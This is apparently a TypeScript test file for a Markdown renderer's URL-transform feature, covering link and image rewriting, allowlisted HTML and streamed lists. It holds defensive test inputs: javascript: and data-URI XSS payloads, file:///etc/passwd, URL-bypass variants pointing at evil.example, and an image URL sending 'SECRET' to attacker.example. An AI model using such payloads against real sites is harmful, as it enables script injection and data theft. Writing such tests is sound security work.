// `urlTransform`: the app decides each link's and picture's address, and Elanor checks what it
// decides as it checks the text's own addresses.
import {readdirSync, readFileSync} from 'node:fs';

import {expect, test} from 'vitest';

import {
  githubTags,
  MarkdownBlocks,
  parse,
  parseBlock,
  type BlockNode,
  type AllowedTags,
  type UrlTransform,
} from '../src/core/index.ts';
import {attacks} from './support/attacks.ts';
import {toHtml} from './support/to-html.ts';

const html = (markdown: string, urlTransform: UrlTransform, allowedTags?: AllowedTags) =>
  toHtml(parse(markdown, {urlTransform, allowedTags}));

const keep: UrlTransform = (_url, _kind, defaultUrl) => defaultUrl;

/** Session pictures through the app's file route, and its own links as its routes. */
const appPaths: UrlTransform = (url, kind, defaultUrl) => {
  if (kind === 'image' && defaultUrl === null) return `/files/raw?path=${encodeURIComponent(url)}`;
  if (url.startsWith('pi://')) return `/${url.slice('pi://'.length)}`;
  return defaultUrl;
};

/** Pictures only through the app's proxy. */
const proxied: UrlTransform = (url, kind, defaultUrl) =>
  kind === 'image' && defaultUrl !== null
    ? `https://proxy.example/?url=${encodeURIComponent(url)}`
    : defaultUrl;

const none: UrlTransform = () => null;

test.each<[string, string, UrlTransform, string, AllowedTags?]>([
  [
    'keeps the default',
    '[a](<https://example.com/a b>) [b](docs/b.md) [c](javascript:alert(1)) ![d](https://example.com/d.png) ![e](e.png)',
    keep,
    '<p><a href="https://example.com/a%20b">a</a> <span data-local="docs/b.md">b</span> c <img src="https://example.com/d.png" alt="d" /> e</p>\n',
  ],
  [
    'widens: a link the default keeps as text, to an app route',
    '[session](pi://sessions/42)',
    appPaths,
    '<p><a href="/sessions/42">session</a></p>\n',
  ],
  [
    'widens: a picture the default keeps as its description, to an app path',
    '![chart](out/chart.png)',
    appPaths,
    '<p><img src="/files/raw?path=out%2Fchart.png" alt="chart" /></p>\n',
  ],
  [
    'rewrites a picture to another web address',
    '![p](https://attacker.example/p.png?d=SECRET)',
    proxied,
    '<p><img src="https://proxy.example/?url=https%3A%2F%2Fattacker.example%2Fp.png%3Fd%3DSECRET" alt="p" /></p>\n',
  ],
  [
    'a path on the site, percent-encoded: a space',
    '[a](a)',
    () => '/a b',
    '<p><a href="/a%20b">a</a></p>\n',
  ],
  [
    'a path on the site, percent-encoded: a quote',
    '![x](x)',
    () => '/x"',
    '<p><img src="/x%22" alt="x" /></p>\n',
  ],
  [
    'a path on the site keeps `..` in its query',
    '![c](c.png)',
    () => '/files/raw?path=../c.png',
    '<p><img src="/files/raw?path=../c.png" alt="c" /></p>\n',
  ],
  [
    'narrows: a link shows its label, a picture its description',
    '[a](https://example.com) ![b](https://example.com/b.png)',
    none,
    '<p>a b</p>\n',
  ],
  [
    'narrows: a local link stays local, as without a transform',
    '[b](docs/b.md)',
    none,
    '<p><span data-local="docs/b.md">b</span></p>\n',
  ],
  [
    'a local link with an address becomes a link',
    '[b](docs/b.md)',
    (url) => `/files/${url}`,
    '<p><a href="/files/docs/b.md">b</a></p>\n',
  ],
  [
    'a link to a mail address, but no picture',
    '[a](x) ![b](y)',
    () => 'mailto:a@example.com',
    '<p><a href="mailto:a@example.com">a</a> b</p>\n',
  ],
  [
    'a reference definition',
    '[s][r] ![c][p]\n\n[r]: pi://sessions/42\n[p]: out/chart.png',
    appPaths,
    '<p><a href="/sessions/42">s</a> <img src="/files/raw?path=out%2Fchart.png" alt="c" /></p>\n',
  ],
  [
    'autolinks',
    '<pi://sessions/42> and <https://example.com>',
    appPaths,
    '<p><a href="/sessions/42">pi://sessions/42</a> and <a href="https://example.com">https://example.com</a></p>\n',
  ],
  [
    'raw HTML an allowlist draws',
    '<a href="pi://sessions/42">s</a> <img src="out/chart.png" alt="c"> <a href="javascript:x">j</a>',
    appPaths,
    '<p><a href="/sessions/42">s</a> <img src="/files/raw?path=out%2Fchart.png" alt="c" /> j</p>\n',
    githubTags,
  ],
  [
    'every address raw HTML holds: each of a source set, and a quote',
    '<picture><source srcset="dark.png 2x, javascript:x 1x, https://e.com/d.png" media="(prefers-color-scheme: dark)"><img src="light.png" alt="l"></picture> <q cite="pi://notes/7">q</q>',
    appPaths,
    '<p><picture><source srcset="/files/raw?path=dark.png 2x, /files/raw?path=javascript%3Ax 1x, https://e.com/d.png" media="(prefers-color-scheme: dark)" /><img src="/files/raw?path=light.png" alt="l" /></picture> <q cite="/notes/7">q</q></p>\n',
    githubTags,
  ],
  [
    'every candidate of a source set, its descriptors as a browser reads them',
    '<picture><source srcset="https://e.com/a.png .5x, https://e.com/b.png 1x, https://e.com/c.png 2e0x, https://e.com/d.png 2x 3x, https://e.com/e.png 100w"><img src="https://e.com/i.png" alt="i"></picture>',
    keep,
    '<p><picture><source srcset="https://e.com/a.png .5x, https://e.com/b.png 1x, https://e.com/c.png 2e0x, https://e.com/e.png 100w" /><img src="https://e.com/i.png" alt="i" /></picture></p>\n',
    githubTags,
  ],
  [
    'narrows the addresses of a tag of the app’s own',
    '<citation srcset="https://e.com/a.png 1x, https://e.com/b.png 2x" background="https://e.com/c.png">x</citation>',
    none,
    '<p><citation>x</citation></p>\n',
    {...githubTags, citation: ['srcset', 'background']},
  ],
  [
    'narrows raw HTML too',
    '<a href="https://example.com">a</a> <img src="https://example.com/b.png" alt="b"> <q cite="https://example.com">c</q>',
    none,
    '<p>a b <q>c</q></p>\n',
    githubTags,
  ],
])('%s', (_, markdown, urlTransform, expected, allowedTags?: AllowedTags) => {
  expect(html(markdown, urlTransform, allowedTags)).toBe(expected);
});

test.each([
  'javascript:alert(1)',
  'JaVaScRiPt:alert(1)',
  ' javascript:alert(1)',
  'java\tscript:alert(1)',
  'data:image/svg+xml,<svg onload=alert(1)>',
  'vbscript:msgbox(1)',
  'file:///etc/passwd',
  '//evil.example/p.png',
  ' //evil.example/p.png',
  '/\t/evil.example/p.png',
  '/\\evil.example/p.png',
  '\\\\evil.example/p.png',
  '/..//evil.example/p.png',
  '/.//evil.example/p.png',
  '/a/..//evil.example/p.png',
  '/a/..\\/evil.example/p.png',
  '/%2e%2e//evil.example/p.png',
  '/%2E.//evil.example/p.png',
  'evil.example/p.png',
  '',
])('a transform that gives %j makes no link and loads no picture', (result) => {
  const markdown = '[a](https://example.com) ![b](https://example.com/b.png)';
  expect(html(markdown, () => result)).toBe('<p>a b</p>\n');
});

test('the transform gets each address as the text has it, its kind, and what the default makes of it', () => {
  const calls: Parameters<UrlTransform>[] = [];
  parse(
    [
      '[a](<https://example.com/a b>) [b](&#106;avascript:x) [c](docs/c.md) [d][r]',
      '![e](https://example.com/e.png) ![f](mailto:f@example.com)',
      '<https://example.com/g> www.example.com h@example.com',
      '',
      '[r]: https://example.com/r',
    ].join('\n'),
    {
      urlTransform: (...call) => {
        calls.push(call);
        return call[2];
      },
    },
  );
  expect(calls).toEqual([
    ['https://example.com/a b', 'link', 'https://example.com/a%20b'],
    ['javascript:x', 'link', null],
    ['docs/c.md', 'link', null],
    ['https://example.com/r', 'link', 'https://example.com/r'],
    ['https://example.com/e.png', 'image', 'https://example.com/e.png'],
    ['mailto:f@example.com', 'image', null],
    ['https://example.com/g', 'link', 'https://example.com/g'],
    ['http://www.example.com', 'link', 'http://www.example.com'],
    ['mailto:h@example.com', 'link', 'mailto:h@example.com'],
  ]);
});

const corpus = new URL('corpus/', import.meta.url);
const texts = [
  ...readdirSync(corpus)
    .filter((file) => file.endsWith('.md'))
    .map((file) => readFileSync(new URL(file, corpus), 'utf8')),
  ...attacks.map(([markdown]) => markdown),
];

test('a transform that keeps the default changes no text', () => {
  for (const text of texts) expect(parse(text, {urlTransform: keep})).toEqual(parse(text));
});

/** A list long enough to stream in parts, each item a link to a session. */
const list = Array.from({length: 60}, (_, item) => `- [session ${item}](pi://sessions/${item})\n`)
  .join('')
  .concat('- last');

const links = (nodes: readonly BlockNode[]) => toHtml(nodes).match(/<a /g)?.length ?? 0;

test('a block in parts parses its complete parts once for a transform, and again for another', () => {
  const [block] = new MarkdownBlocks().update(list).open;
  if (block?.parts === undefined) throw new Error('the list streams in one part');
  const first = parseBlock(block, {urlTransform: appPaths, open: true});
  const again = parseBlock(block, {urlTransform: appPaths, open: true});
  const [firstList, againList] = [first.nodes[0], again.nodes[0]];
  if (firstList?.type !== 'list' || againList?.type !== 'list') throw new Error('not a list');
  expect(againList.children[0]).toBe(firstList.children[0]);
  expect(links(first.nodes)).toBe(60);
  expect(links(parseBlock(block, {urlTransform: none, open: true}).nodes)).toBe(0);
  // Its complete part, the 60 items before `- last`, read without `definitions`, the last argument.
  const complete = (urlTransform: UrlTransform) =>
    block.parts?.complete.flatMap((part) => part.nodes(false, urlTransform, undefined)) ?? [];
  expect(links(complete(appPaths))).toBe(60);
  expect(links(complete(none))).toBe(0);
});
